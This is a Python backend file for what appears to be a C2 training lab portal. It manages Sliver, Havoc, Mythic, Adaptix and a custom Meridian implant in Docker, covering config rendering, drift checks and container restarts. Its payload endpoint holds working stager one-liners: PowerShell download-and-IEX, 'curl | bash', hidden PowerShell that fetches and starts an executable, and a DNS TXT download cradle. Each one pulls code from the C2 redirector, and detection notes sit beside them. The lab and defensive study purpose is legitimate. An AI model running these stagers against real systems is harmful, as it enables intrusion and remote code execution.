    """Execute lifecycle action (start/stop/restart) on a C2Stack container."""
    clean_target = service_name.lower()
    if clean_target not in _ports():
        # Allow-list: the endpoint controls Docker, so an unrecognised name must
        # not fall through to a substring match that could hit another container.
        raise HTTPException(status_code=404, detail=f"unknown service '{service_name}'")

    docker_containers = get_docker_containers()
    target_c = _find_service_container(docker_containers, clean_target)
    target_id = target_c.get("Id") if target_c else None

    if not target_id:
        raise HTTPException(
            status_code=404,
            detail=(
                f"No unambiguous container for service '{service_name}' in Compose "
                f"project '{os.environ.get('COMPOSE_PROJECT_NAME', 'c2stack')}'"
            ),
        )

    ok = run_container_lifecycle(target_id, action)
    return {
        "status": "ok" if ok else "error",
        "action": action,
        "service": service_name,
        "container_id": target_id,
    }


@app.get("/api/containers/{service_name}/logs")
def container_logs(service_name: str, tail: int = 100) -> dict[str, Any]:
    """Fetch logs from container via Docker socket or CLI."""
    docker_containers = get_docker_containers()
    clean_target = service_name.lower()
    target_c = _find_service_container(docker_containers, clean_target)
    target_id = target_c.get("Id") if target_c else None

    if not target_id:
        return {
            "service": service_name,
            "status": "unavailable",
            "logs": (
                f"[{datetime.now(UTC).strftime('%H:%M:%S')}] Service "
                f"'{service_name}' container not currently found in docker ps."
            ),
        }

    logs = get_container_logs(target_id, tail=tail)
    return {"service": service_name, "logs": logs}



@app.post("/api/redirector/test")
def test_redirector_flow(req: RedirectorTestRequest) -> dict[str, Any]:
    """Delegate the legacy simulator route to the real redirector probe."""
    return cb.probe_redirector(req.url_path, req.headers, req.method)


@app.post("/api/dns/dissect")
def dissect_dns_tunnel(req: DnsDissectRequest) -> dict[str, Any]:
    """Dissect and visualize Base32 DNS TXT covert tunneling as implemented in Meridian C2.

    Breaks commands down into safe RFC 1035 labels and simulates server reassembly.
    """
    raw_bytes = req.payload_text.encode("utf-8")
    # Base32 encode without padding for clean DNS labels
    b32_encoded = base64.b32encode(raw_bytes).decode("ascii").rstrip("=")

    # Meridian splits into 36-character chunk labels
    chunk_size = 36
    chunks = [b32_encoded[i : i + chunk_size] for i in range(0, len(b32_encoded), chunk_size)]
    total_chunks = len(chunks)

    dissected_packets = []
    for idx, chunk in enumerate(chunks, start=1):
        fqdn = f"{idx:02d}.{req.session_id}.{chunk}.{req.domain_suffix}".lower()
        dissected_packets.append({
            "sequence": idx,
            "total": total_chunks,
            "chunk_data": chunk,
            "chunk_len": len(chunk),
            "generated_query": fqdn,
            "query_type": "TXT",
            "udp_port": 15353,
            "label_safe": len(chunk) <= 63,
        })

    return {
        "original_payload": req.payload_text,
        "byte_length": len(raw_bytes),
        "base32_length": len(b32_encoded),
        "total_packets": total_chunks,
        "session_id": req.session_id,
        "domain_suffix": req.domain_suffix,
        "encryption_cipher": "X25519 ECDH + HKDF-SHA256 + AES-256-GCM",
        "wire_protocol": "UDP DNS Port 5353 (Host: 15353)",
        "packets": dissected_packets,
        "educational_notes": [
            (
                "Why Base32? Base32 uses only A-Z and 2-7, which comply strictly "
                "with RFC 1035 case-insensitive DNS hostname characters."
            ),
            (
                "Why 36-byte chunks? DNS labels cannot exceed 63 bytes. Meridian "
                "caps chunks at 36 chars to ensure sequence headers and domain "
                "suffix fit comfortably."
            ),
            (
                "Why UDP 15353? Windows mDNS occupies 5353 on the host; C2Stack "
                "maps host UDP 15353 to the container's 5353 port."
            ),
            (
                "Defensive Detection: High-frequency TXT lookups with high Shannon "
                "entropy are prime targets for Sigma rules and Zeek DNS log analysis."
            ),
        ],
    }


@app.get("/api/payloads")
def get_payload_studio() -> dict[str, Any]:
    """Return command syntax, delivery one-liners, and detection profiles for all 5 frameworks."""
    victim_ip = _victim_ip()
    redirector_port = _cfg_int("redirector_http_port", 80)
    header_name = _cfg("c2_header_name")
    header_value = _cfg("c2_header_value")
    prefixes = _prefixes()
    dns_domain = _cfg("meridian_dns_domain")
    adaptix_port = _cfg_int("adaptix_ts_port", 4321)
    mythic_ui_port = _cfg_int("mythic_ui_port", 7443)
    meridian_http = f"http://{victim_ip}:{redirector_port}{prefixes['meridian']}"
    return {
        "meridian": {
            "name": "Meridian C2",
            "description": (
                "Ultra-lightweight, zero-dependency Go implant with dual HTTP & "
                "DNS TXT tunneling."
            ),
            "stagers": {
                "powershell_http": (
                    f'$wc=New-Object Net.WebClient; $wc.Headers.Add('
                    f'"{header_name}","{header_value}"); '
                    f'IEX($wc.DownloadString("{meridian_http}"))'
                ),
                "powershell_dns": (
                    '$cmd = (Resolve-DnsName -Name "init.' + dns_domain
                    + '" -Type TXT -Server "' + victim_ip
                    + '").Strings; '
                    'IEX([System.Text.Encoding]::UTF8.GetString('
                    '[System.Convert]::FromBase64String($cmd)))'
                ),
                "bash_curl": (
                    f'curl -s -H "{header_name}: {header_value}" '
                    f"http://{victim_ip}:{redirector_port}{prefixes['meridian']} | bash"
                ),
                "binary_compile": (
                    "GOOS=windows GOARCH=amd64 go build -ldflags=\"-s -w\" "
                    "-o parallax-windows-amd64.exe ./implant"
                ),
            },
            "detection": {
                "network": (
                    "High-frequency DNS TXT queries (UDP/15353) or HTTP requests "
                    "carrying custom header."
                ),
                "host": (
                    "Process execution without disk artifacts if using memory staging."
                ),
                "event_ids": [
                    "Event ID 4688 (Process Creation)",
                    "Sysmon Event ID 22 (DNS Query)",
                ],
            },
        },
        "sliver": {
            "name": "BishopFox Sliver",
            "description": (
                "Enterprise-grade Go implant framework supporting in-memory .NET "
                "execution, BOFs, and lateral movement."
            ),
            "stagers": {
                "generate_session": (
                    f"sliver > generate --http {victim_ip}:{redirector_port}"
                    f"{prefixes['sliver']} --os windows --arch amd64 "
                    "--save ./implant.exe"
                ),
                "powershell_c2": (
                    'powershell -w hidden -c "IEX(New-Object Net.WebClient).'
                    f"DownloadFile('http://{victim_ip}:{redirector_port}"
                    f"{prefixes['sliver']}', '$env:TEMP\\svc.exe'); "
                    "Start-Process '$env:TEMP\\svc.exe'\""
                ),
                "execute_assembly": (
                    "sliver (session) > execute-assembly /opt/tools/Rubeus.exe triage"
                ),
            },
            "detection": {
                "network": (
                    "Configurable HTTP C2 profile, mTLS on port 8888, WireGuard "
                    "tunneling."
                ),
                "host": (
                    "CLR loading into unmanaged processes via execute-assembly, "
                    "RWX memory allocations."
                ),
                "event_ids": [
                    "Sysmon Event ID 7 (Image Loaded - clr.dll)",
                    "Sysmon Event ID 10 (ProcessAccess)",
                ],
            },
        },
        "havoc": {
            "name": "Havoc C2",
            "description": (
                "Modern C++ Demon payload featuring indirect syscalls, API hashing, "
                "and Ekko/Zilean sleep masking."
            ),
            "stagers": {
                "demon_build": (
                    "Havoc Client -> Attack -> Payload -> Format: Windows EXE/DLL -> "
                    "Indirect Syscalls: Enabled -> Sleep Technique: Ekko"
                ),
                "delivery": (
                    f'curl -H "{header_name}: {header_value}" '
                    f"http://{victim_ip}:{redirector_port}{prefixes['havoc']} "
                    "-o payload.exe"
                ),
            },
            "detection": {
                "network": "HTTP/HTTPS heartbeats with custom user-agents and jitter.",
                "host": "Sleep obfuscation changes thread permissions to RW/RX dynamically.",
                "event_ids": [
                    "Sysmon Event ID 8 (CreateRemoteThread)",
                    "Sysmon Event ID 1 (Process Creation)",
                ],
            },
        },
        "adaptix": {
            "name": "Adaptix C2",
            "description": (
                "Go-based post-exploitation teamserver for multiplayer operations "
                "with Gopher TCP agent."
            ),
            "stagers": {
                "client_connect": (
                    f"Adaptix Qt GUI Client -> Endpoint: {victim_ip}:{adaptix_port} "
                    "-> User: operator (or headless REST: POST /endpoint/login, "
                    "see Module 4)"
                ),
                "stager_cmd": (
                    'powershell -c "Invoke-WebRequest -Uri http://'
                    f"{victim_ip}:{redirector_port}{prefixes['adaptix']} "
                    '-OutFile agent.exe"'
                ),
            },
            "detection": {
                "network": "Raw TCP/mTLS egress or HTTP sync calls on port 80.",
                "host": "Beacon check-in routines and thread injection.",
                "event_ids": ["Sysmon Event ID 3 (Network Connection)"],
            },
        },
        "mythic": {
            "name": "Mythic C2",
            "description": (
                "Multi-agent collaborative framework (Apollo for Windows, Poseidon "
                "for Linux/macOS). Latest stable = 3.4.0.61 (v4 ships profiles "
                "built-in, not yet GA)."
            ),
            "stagers": {
                "rest_login": (
                    f"POST http://{victim_ip}:{mythic_ui_port}/auth with username "
                    "mythic_admin and the local MYTHIC_ADMIN_PASSWORD from Docker/.env"
                ),
                "payload_build": (
                    "create_c2parameter_instance_webhook -> "
                    "start_stop_profile_webhook -> createpayload_webhook "
                    "(payloadDefinition JSON-STRING, build_parameters as LIST; "
                    "C2 shape: bare callback_host "
                    f"http://{victim_ip} + full-path post_uri "
                    f"{prefixes['mythic']}/data) -> download exe via "
                    "GET /direct/download/<uuid>. Verified working incl. keying + "
                    "COFF; see Docker/mythic/README.md and Module 5."
                ),
                "ui_url": (
                    f"http://{victim_ip}:{mythic_ui_port} (REST/psql surface; "
                    "the browser UI is upstream optional containers we don't ship)"
                ),
            },
            "detection": {
                "network": "Customizable HTTP profile mimicking common CDN streaming services.",
                "host": "Assembly loading, named pipe IPC.",
                "event_ids": ["Sysmon Event ID 17/18 (Pipe Created/Connected)"],
            },
        },
    }


# ============================================================================
# Real backend operations (tasking, payloads, victim) - see c2backends.py
# ============================================================================
import c2backends as cb  # noqa: E402


class TaskRequest(BaseModel):
    session_id: str = Field(..., description="Session/callback id")
    backend: str = Field(..., description="meridian | mythic | havoc | adaptix | sliver")
    command: str = Field(..., description="Raw command line (alias commands take "
                                           "a plain string, not JSON)")
    task_command: str | None = Field(
        None, description="Optional Mythic command name (default 'shell')")
    params: Any = Field(
        None, description="Optional command params; strings pass through, "
                          "other values are JSON-encoded")
    callback_id: int | None = Field(None, description="Mythic callback id")
    wait: int = Field(25, description="Seconds to collect output")
    upload_data_b64: str | None = Field(
        None, description="Havoc `upload` file bytes (base64); required with "
                           "`upload <remote-path>` since the wire carries "
                           "b64(remote)+b64(content)")


@app.get("/api/ops/summary")
def ops_summary() -> dict[str, Any]:
    """What the portal can actually DO right now, probed live."""
    out: dict[str, Any] = {}
    try:
        rows = cb.mythic_psql(
            "SELECT id, name, container_running FROM payloadtype;",
            ["id", "name", "container_running"])
        out["mythic"] = {
            "ok": True,
            "payload_types": [{"id": r.get("id"), "name": r.get("name"),
                               "running": r.get("container_running") == "t"}
                              for r in rows],
        }
    except Exception as exc:  # noqa: BLE001
        out["mythic"] = {"ok": False, "error": str(exc)[:200]}
    try:
        cbs = cb.mythic_psql("SELECT id, name, container_running FROM c2profile ORDER BY id;",
                             ["id", "name", "container_running"])
        out["mythic"]["c2_profiles"] = [
            {"id": r.get("id"), "name": r.get("name"), "running": r.get("container_running") == "t"}
            for r in cbs
        ]
    except Exception as exc:  # noqa: BLE001
        out["mythic"]["c2_profiles_error"] = str(exc)[:200]
    try:
        out["meridian"] = {"ok": True, "sessions": len(cb.meridian_sessions())}
    except Exception as exc:  # noqa: BLE001
        out["meridian"] = {"ok": False, "error": str(exc)[:200]}
    out["victim"] = {"reachable": cb.victim_reachable(), "ssh_target": cb.VICTIM_SSH or None}

    # Adaptix: official REST API at /endpoint (login -> listeners/agents).
    try:
        import adaptix_client as ax
        ac = ax.AdaptixClient()
        ac.login()
        out["adaptix"] = {
            "ok": True,
            "auth": "rest /endpoint/login",
            "listeners": ac.list_listeners(),
        }
    except Exception as exc:  # noqa: BLE001
        out["adaptix"] = {"ok": False, "error": str(exc)[:300]}

    # Havoc: teamserver state is visible in its logs; no REST API exists in 0.7.
    out["havoc"] = {
        "ok": True,
        "note": ("Havoc 0.7 exposes NO REST/gRPC API - the operator protocol is "
                 "WebSocket+TLS on 40056. The portal drives it via a raw "
                 "WebSocket client (see /api/ops/havoc/*)."),
        "teamserver": f"havoc:{_cfg_int('havoc_ts_port', 40056)} "
                        "(operator WebSocket; victim-facing callback goes "
                        "through the redirector, not here)",
        "user": "5pider",
    }
    out["redirector"] = {
        "decoy": cb.probe_redirector("/", timeout=5.0),
        "meridian": cb.probe_redirector(
            f"{_prefix('meridian')}/",
            {_cfg("c2_header_name"): _cfg("c2_header_value")}, timeout=5.0),
    }
    return out


class LabConfigUpdate(BaseModel):
    """Partial update: only the keys present are changed. An empty string
    clears an override and falls back to env/default."""
    values: dict[str, Any] = Field(
        ..., description="Setting key -> new value (see GET /api/config)")
    clear: list[str] = Field(
        default_factory=list, description="Setting keys to reset to env/default")


@app.get("/api/config")
def get_lab_config() -> dict[str, Any]:
    """Every operator-configurable setting, its current value and provenance.

    This is the endpoint the config UI renders from; it is also the honest
    answer to "what is this lab actually using right now" - resolved values,
    not the defaults someone remembers from the docs.
    """
    return {
        "ok": True,
        "settings": labconfig.snapshot(),
        "config_path": labconfig.CONFIG_PATH,
        "env_lines": labconfig.env_lines(),
        "discovered": labconfig.observed(),
        "notes": {
            "portal_scope": "Applied immediately. Drives stagers, build "
                            "defaults and everything the portal hands to a "
                            "teamserver API.",
            "stack_scope": "Read by OTHER containers when they boot (Apache "
                           "routes, Havoc's rendered profile, Meridian's "
                           "listener config). Save, then press 'Render config "
                           "for the stack' to write the lab_render files, then "
                           "restart the named containers. Host-port changes "
                           "require a Compose recreate, not a container restart.",
        },
    }


class RestartRenderedRequest(BaseModel):
    targets: list[str] = Field(
        default_factory=list,
        description="Rendered consumer targets to restart: redirector, meridian, havoc",
    )
    confirm: bool = Field(
        False,
        description="Must be true - explicit confirmation for a disruptive restart",
    )


def _read_local_text_file(path: str) -> str | None:
    try:
        with open(path, encoding="utf-8") as fh:
            return fh.read()
    except OSError:
        return None


def _read_container_text_file(container_id: str, path: str, timeout: int = 10) -> str | None:
    """Read one fixed file from a resolved container (read-only docker exec)."""
    if not container_id:
        return None
    try:
        done = subprocess.run(
            ["docker", "exec", container_id, "cat", path],
            capture_output=True, timeout=timeout, check=False)
    except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
        return None
    if done.returncode != 0 or not done.stdout:
        return None
    return done.stdout.decode("utf-8", "replace")


def _expected_drift_configs() -> tuple[dict[str, str | None], dict[str, str]]:
    """Compute the configs the current settings should produce (no writes)."""
    import lagrender

    expected: dict[str, str | None] = {
        "redirector": None, "meridian": None, "havoc": None}
    errors: dict[str, str] = {}
    tdir = lagrender.TEMPLATE_DIR

    redirector_tpl = _read_local_text_file(
        os.path.join(tdir, "c2stack.conf.template"))
    if redirector_tpl is None:
        errors["redirector"] = f"redirector template missing in {tdir}"
    else:
        try:
            expected["redirector"] = lagrender.render_redirector(redirector_tpl)
        except Exception as exc:  # noqa: BLE001 - surfaced as unknown state
            errors["redirector"] = f"redirector render failed: {str(exc)[:200]}"

    try:
        expected["meridian"] = json.dumps(
            lagrender.render_meridian(), indent=2) + "\n"
    except Exception as exc:  # noqa: BLE001
        errors["meridian"] = f"meridian render failed: {str(exc)[:200]}"

    havoc_tpl = _read_local_text_file(os.path.join(tdir, "havoc.yaotl"))
    if havoc_tpl is None:
        errors["havoc"] = f"havoc template missing in {tdir}"
    else:
        try:
            expected["havoc"] = lagrender.render_havoc_profile(havoc_tpl)
        except Exception as exc:  # noqa: BLE001
            errors["havoc"] = f"havoc render failed: {str(exc)[:200]}"

    return expected, errors


def _meridian_fields(text: str) -> dict[str, str]:
    try:
        data = json.loads(text)
    except (TypeError, ValueError):
        return {}
    out: dict[str, str] = {}
    listeners = data.get("listeners") if isinstance(data, dict) else None
    if not isinstance(listeners, list):
        return out
    for listener in listeners:
        if not isinstance(listener, dict):
            continue
        transport = listener.get("transport")
        if listener.get("domain"):
            out["meridian_dns_domain"] = str(listener["domain"])
        if transport == "http":
            if listener.get("uri_prefix"):
                out["meridian_uri_prefix"] = str(listener["uri_prefix"])
            if listener.get("expect_header_name"):
                out["c2_header_name"] = str(listener["expect_header_name"])
            if listener.get("expect_header_value"):
                out["c2_header_value"] = str(listener["expect_header_value"])
    return out


def _drift_changed_fields(
    target: str,
    expected: str | None,
    comparison: str | None,
) -> list[str]:
    if expected is None or comparison is None:
        return []
    parser = {
        "redirector": _vhost_fields,
        "meridian": _meridian_fields,
        "havoc": _havoc_fields,
    }.get(target)
    if parser is None:
        return []
    left, right = parser(expected), parser(comparison)
    return sorted(
        key for key in set(left) | set(right) if left.get(key) != right.get(key))


def build_drift_report() -> dict[str, Any]:
    """Compare expected -> last render -> live container config (read-only)."""
    import lagrender

    containers = get_docker_containers()
    expected, errors = _expected_drift_configs()
    targets: dict[str, Any] = {}
    target_counts: dict[str, int] = {}
    for target in drift.RESTARTABLE_TARGETS:
        spec = drift.TARGET_SPECS[target]
        render_path = getattr(lagrender, spec["render_attr"])
        rendered = _read_local_text_file(render_path)
        container = _find_service_container(containers, spec["service"])
        live = None
        if container and container.get("Id"):
            live = _read_container_text_file(str(container["Id"]), spec["live_path"])
        status = drift.target_drift(
            expected.get(target), rendered, live,
            expected_error=errors.get(target))
        comparison = live if live is not None else rendered
        status.update({
            "target": target,
            "service": spec["service"],
            "restartable": True,
            "container_found": container is not None,
            "render_file": render_path,
            "live_path": spec["live_path"],
            "changed_fields": _drift_changed_fields(
                target, expected.get(target), comparison),
        })
        targets[target] = status
        target_counts[status["state"]] = target_counts.get(status["state"], 0) + 1

    compose_settings: dict[str, Any] = {}
    compose_counts: dict[str, int] = {}
    for key, spec in drift.PORT_SETTINGS.items():
        default = labconfig.SETTINGS.get(key, {}).get("default", "0")
        try:
            saved = labconfig.get_int(key, int(default))
        except (TypeError, ValueError):
            saved = 0
        container = _find_service_container(containers, spec["service"])
        info = drift.compose_port_drift(
            saved, container, spec["private_port"], spec["protocol"])
        info.update({
            "key": key,
            "label": labconfig.SETTINGS.get(key, {}).get("label", key),
            "service": spec["service"],
            "value": saved,
            "private_port": spec["private_port"],
            "protocol": spec["protocol"],
        })
        compose_settings[key] = info
        compose_counts[info["state"]] = compose_counts.get(info["state"], 0) + 1

    seed_container = _find_service_container(containers, "mythic_httpx")
    seed_text = None
    if seed_container and seed_container.get("Id"):
        seed_text = _read_container_text_file(
            str(seed_container["Id"]),
            "/Mythic/httpx/c2_code/agent_configs.json")
    seed = drift.httpx_seed_drift(
        seed_text,
        _cfg("c2_header_name"),
        _cfg("c2_header_value"),
        _cfg("mythic_httpx_uri_prefix"),
    )
    seed.update({
        "service": "mythic_httpx",
        "manual": True,
        "container_found": seed_container is not None,
        "path": "/Mythic/httpx/c2_code/agent_configs.json",
    })

    return {
        "ok": True,
        "checked_at": datetime.now(UTC).isoformat(),
        "targets": targets,
        "summary": target_counts,
        "restart_required_targets": [
            name for name, info in targets.items()
            if info["state"] == "restart_required"],
        "render_required_targets": [
            name for name, info in targets.items()
            if info["state"] == "render_required"],
        "compose": {
            "settings": compose_settings,
            "summary": compose_counts,
            "recreate_required": [
                key for key, info in compose_settings.items()
                if info["state"] == "recreate_required"],
        },
        "static_seed": seed,
        "restartable_targets": list(drift.RESTARTABLE_TARGETS),
    }


@app.get("/api/config/drift")
def get_config_drift() -> dict[str, Any]:
    """Read-only per-consumer drift between settings, lab_render, and live files."""
    return build_drift_report()


def _braced_block(text: str, name: str) -> str:
    """Return the contents of the first ``name { ... }`` block."""
    match = re.search(rf"(?m)^[ \t]*{re.escape(name)}\s*\{{", text)
    if not match:
        return ""
    start = text.find("{", match.start())
    depth = 0
    for idx in range(start, len(text)):
        if text[idx] == "{":
            depth += 1
        elif text[idx] == "}":
            depth -= 1
            if depth == 0:
                return text[start + 1:idx]
    return ""


def _strip_named_blocks(text: str, name: str) -> str:
    """Remove every ``name { ... }`` block (balanced braces) from text."""
    pattern = re.compile(rf"(?m)^[ \t]*{re.escape(name)}\s*\{{")
    out: list[str] = []
    pos = 0
    while True:
        match = pattern.search(text, pos)
        if not match:
            break
        start = text.find("{", match.start())
        depth = 0
        end = len(text)
        for idx in range(start, len(text)):
            if text[idx] == "{":
                depth += 1
            elif text[idx] == "}":
                depth -= 1
                if depth == 0:
                    end = idx + 1
                    break
        out.append(text[pos:match.start()])
        pos = end
    out.append(text[pos:])
    return "".join(out)


def _havoc_fields(text: str) -> dict[str, str]:
    """Values baked into a Havoc profile. Shared by discovery (live file) and
    the portal's own last render, so the two are comparable field by field."""
    out: dict[str, str] = {}
    host = re.search(r'Hosts\s*=\s*\[\s*"([^"]+)"', text)
    if host:
        out["victim_redirector_ip"] = host.group(1)
    # PortConn is the host-facing redirector port; PortBind is the listener's
    # in-container bind port (80). Prefer PortConn, fall back to PortBind for
    # older rendered profiles.
    port = (re.search(r"PortConn\s*=\s*(\d+)", text)
            or re.search(r"PortBind\s*=\s*(\d+)", text))
    if port:
        out["redirector_http_port"] = port.group(1)
    uri = re.search(r'Uris\s*=\s*\[\s*"([^"]+)"', text)
    if uri:
        out["havoc_uri_prefix"] = uri.group(1).rstrip("/")
    http_block = _braced_block(text, "Http")
    if http_block:
        # Scope header extraction to the listener's request Headers array;
        # Response { Headers } belongs to server replies, not the gate.
        request_part = _strip_named_blocks(http_block, "Response")
        header = re.search(
            r"Headers\s*=\s*\[\s*\"([A-Za-z0-9!#$%&'*+\-.^_`|~]+):\s*([^\"]+)\"",
            request_part,
        )
        if header:
            out["c2_header_name"] = header.group(1)
            out["c2_header_value"] = header.group(2)
    return out


def _unescape_apache_literal(value: str) -> str:
    """Invert the backslash escaping applied by lagrender._escape_regex()."""
    return re.sub(r"\\(.)", r"\1", value)


def _vhost_fields(text: str) -> dict[str, str]:
    """Route prefixes + header gate from a rendered Apache vhost.

    Positional mapping: the template emits routes in mythic, mythic-httpx,
    sliver, havoc, adaptix, meridian order, so the REQUEST_URI conds map to
    settings by position. Preserve the legacy five-route order for old vhosts
    that predate the httpx route.
    """
    out: dict[str, str] = {}
    conds = re.findall(r"RewriteCond %\{REQUEST_URI\} \^(.+?)\(/\|", text)
    if len(conds) >= 6:
        order = ["mythic_uri_prefix", "mythic_httpx_uri_prefix",
                 "sliver_uri_prefix", "havoc_uri_prefix",
                 "adaptix_uri_prefix", "meridian_uri_prefix"]
    else:
        order = ["mythic_uri_prefix", "sliver_uri_prefix",
                 "havoc_uri_prefix", "adaptix_uri_prefix", "meridian_uri_prefix"]
    for cond, key in zip(conds, order, strict=False):
        out[key] = _unescape_apache_literal(cond)
    gate = re.search(
        r"RewriteCond %\{HTTP:([A-Za-z0-9!#$%&'*+\-.^_`|~]+)\} \^(.+?)\$ \[NC\]",
        text,
    )
    if gate:
        out["c2_header_name"] = gate.group(1)
        out["c2_header_value"] = _unescape_apache_literal(gate.group(2))
    return out


def _observe_live_stack() -> dict[str, str]:
    """Learn what the running containers actually use, before rendering.

    Without this the renderer would stamp documented defaults over live state:
    the Meridian DNS domain lives in its state volume from first boot, so a lab
    using c2.cadre.local would get silently re-pointed to the default
    c2.lab.local - a DNS C2 channel answering for nothing. Discovery only
    fills in values nobody set explicitly, so it can never override intent.

    It also never adopts state the portal itself wrote: live values are
    compared against the portal's last render, and anything identical is
    skipped. Otherwise clearing a setting ("back to default") would be
    defeated - discovery would re-learn the stale live value, still present
    because the containers have not been recreated yet, and stamp it straight
    back into the new render.
    """
    import lagrender

    def _cat(container: str, path: str) -> str | None:
        try:
            done = subprocess.run(
                ["docker", "exec", container, "cat", path],
                capture_output=True, timeout=20, check=False)
            if done.returncode == 0 and done.stdout:
                return done.stdout.decode("utf-8", "replace")
        except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
            pass
        return None

    def _rendered(name: str) -> str | None:
        try:
            with open(os.path.join(lagrender.RENDER_DIR, name), encoding="utf-8") as fh:
                return fh.read()
        except OSError:
            return None

    live: dict[str, str] = {}
    try:
        live.update(_havoc_fields(
            _cat(cb.resolve_container("havoc"),
                 "/opt/havoc/teamserver/data/havoc.yaotl") or ""))
    except Exception:  # noqa: BLE001 - discovery is best-effort by design
        pass
    try:
        raw = _cat(cb.resolve_container("meridian"), "/root/.meridian/config.json")
        data = json.loads(raw or "{}")
        domains = {li.get("domain") for li in data.get("listeners", [])
                   if li.get("domain")}
        if len(domains) == 1:
            live["meridian_dns_domain"] = domains.pop()
    except Exception:  # noqa: BLE001
        pass
    try:
        live.update(_vhost_fields(
            _cat(cb.resolve_container("redirector"),
                 "/etc/apache2/sites-available/c2stack.conf") or ""))
    except Exception:  # noqa: BLE001
        pass

    # What the portal last wrote. Anything live that matches it is our own
    # output, not external state, and must not be adopted.
    last: dict[str, str] = {}
    try:
        rendered_havoc = _rendered("havoc/havoc.yaotl")
        if rendered_havoc is not None:
            last.update(_havoc_fields(rendered_havoc))
        rendered_meridian = _rendered("meridian/config.json")
        if rendered_meridian is not None:
            try:
                data = json.loads(rendered_meridian)
                domains = {li.get("domain")
                           for li in data.get("listeners", [])
                           if li.get("domain")}
                if len(domains) == 1:
                    last["meridian_dns_domain"] = domains.pop()
            except (ValueError, AttributeError):
                pass
        rendered_vhost = _rendered("redirector/c2stack.conf")
        if rendered_vhost is not None:
            last.update(_vhost_fields(rendered_vhost))
    except Exception:  # noqa: BLE001
        pass

    found = {k: v for k, v in live.items() if last.get(k) != v}
    for key, value in found.items():
        labconfig.observe(key, value)
    return found


@app.post("/api/config/apply", dependencies=[Depends(verify_operator_auth)])
def apply_lab_config() -> dict[str, Any]:
    """Render the sibling containers' config files from the current settings.

    This is what makes stack-scope settings a one-click operation instead of
    "edit .env by hand and recreate". The portal writes real files into the
    shared render volume; each consumer entrypoint prefers them and falls back
    to its own environment rendering when they are absent.

    Rendering is NOT applying: the target containers must still restart to
    re-read their config, and that is reported per target rather than done
    silently (restarting a live C2 backend under an operator mid-operation is
    not a side effect a settings form should trigger without being explicit).
    """
    import lagrender
    before = {
        target: _read_local_text_file(
            getattr(lagrender, drift.TARGET_SPECS[target]["render_attr"]))
        for target in drift.RESTARTABLE_TARGETS
    }
    discovered = _observe_live_stack()
    try:
        result = lagrender.render_all()
    except Exception as exc:  # noqa: BLE001
        raise HTTPException(status_code=500,
                            detail=f"render failed: {exc}") from exc
    changed_targets: list[str] = []
    for written in result.get("written", []):
        target = written.get("target")
        if target not in before:
            continue
        path = written.get("path") or getattr(
            lagrender, drift.TARGET_SPECS[target]["render_attr"])
        if _read_local_text_file(path) != before[target]:
            changed_targets.append(target)
    result["discovered_from_stack"] = discovered
    result["changed_targets"] = changed_targets
    result["restart_required"] = changed_targets
    return result


@app.post("/api/config/restart", dependencies=[Depends(verify_operator_auth)])
def restart_rendered_containers(req: RestartRenderedRequest) -> dict[str, Any]:
    """Restart explicitly confirmed rendered consumers only.

    Rendering writes files; restarting a live C2 backend remains a separate,
    confirmation-gated action. Only redirector/meridian/havoc are restartable
    here; host-port changes need a Compose recreate and are refused by the
    target allowlist.
    """
    if req.confirm is not True:
        raise HTTPException(
            status_code=400,
            detail="explicit confirmation required (confirm=true)",
        )
    targets, errors = drift.validate_restart_targets(req.targets)
    if errors:
        raise HTTPException(status_code=400, detail="; ".join(errors))

    containers = get_docker_containers()
    project = os.environ.get("COMPOSE_PROJECT_NAME", "c2stack")
    results: list[dict[str, Any]] = []
    for target in targets:
        service = drift.TARGET_SPECS[target]["service"]
        container = _find_service_container(containers, service)
        if not container or not container.get("Id"):
            results.append({
                "target": target,
                "service": service,
                "ok": False,
                "container_id": None,
                "error": (
                    f"No unambiguous container for service '{service}' in "
                    f"Compose project '{project}'"
                ),
            })
            continue
        container_id = str(container["Id"])
        ok = run_container_lifecycle(container_id, "restart")
        results.append({
            "target": target,
            "service": service,
            "ok": bool(ok),
            "container_id": container_id,
            "error": None if ok else "restart command failed",
        })
    return {
        "ok": all(item["ok"] for item in results),
        "action": "restart",
        "results": results,
        "restarted": [item["target"] for item in results if item["ok"]],
        "failed": [item["target"] for item in results if not item["ok"]],
    }


@app.get("/api/config/rendered")
def get_rendered_configs() -> dict[str, Any]:
    """What the portal has actually written for the other containers.

    Useful when a route misbehaves: this shows the file the consumer will read
    rather than the setting that was intended.
    """
    import lagrender
    out: dict[str, Any] = {}
    for name, path in (("redirector", lagrender.REDIRECTOR_CONF),
                       ("meridian", lagrender.MERIDIAN_CONFIG),
                       ("havoc", lagrender.HAVOC_PROFILE)):
        try:
            with open(path, encoding="utf-8") as fh:
                out[name] = {"path": path, "content": fh.read()}
        except OSError:
            out[name] = {"path": path, "content": None,
                         "note": "not rendered yet - the container is using "
                                 "its own environment rendering"}
    return {"ok": True, "rendered": out}


@app.post("/api/config", dependencies=[Depends(verify_operator_auth)])
def update_lab_config(req: LabConfigUpdate) -> dict[str, Any]:
    """Persist lab settings from the UI.

    Rejects unknown keys and malformed values instead of storing them: a
    typo'd setting that silently does nothing is the worst outcome here,
    because the operator would believe they had re-pointed their implants.
    """
    for key in req.clear:
        if key not in labconfig.SETTINGS:
            raise HTTPException(status_code=400,
                                detail=f"unknown setting '{key}'")
        labconfig.clear(key)
        # Forget any discovered live value too: otherwise the next render's
        # discovery pass would re-learn the stale value still present in the
        # not-yet-recreated containers and stamp it straight back in, making
        # "reset to default" silently do nothing.
        labconfig.forget(key)
    applied, errors = labconfig.set_overrides(req.values or {})
    if errors:
        raise HTTPException(status_code=400, detail="; ".join(errors))
    return {
        "ok": True,
        "applied": applied,
        "cleared": req.clear,
        "settings": labconfig.snapshot(),
        "env_file": labconfig.render_env_file(),
        "restart_required": sorted(
            k for k, spec in labconfig.SETTINGS.items()
            if spec["scope"] == "stack"
            and (k in applied or k in req.clear)),
    }


@app.get("/api/config/env-file")
def download_lab_env() -> Response:
    """The Docker/.env lines for stack-scope settings, ready to copy.

    Portal-scope values are intentionally excluded: the portal persists them
    itself, so writing them here too would create two sources of truth that
    could disagree.
    """
    return Response(
        content=labconfig.render_env_file(),
        media_type="text/plain",
        headers={"Content-Disposition":
                 "attachment; filename=c2stack-lab.env"},
    )


def _dispatch_adaptix_task(agent_id: str, cmdline: str) -> dict[str, Any]:
    """Submit one Adaptix AxScript command and require a correlated task ID."""
    import adaptix_client as ax
    ac = ax.AdaptixClient()
    ac.login()
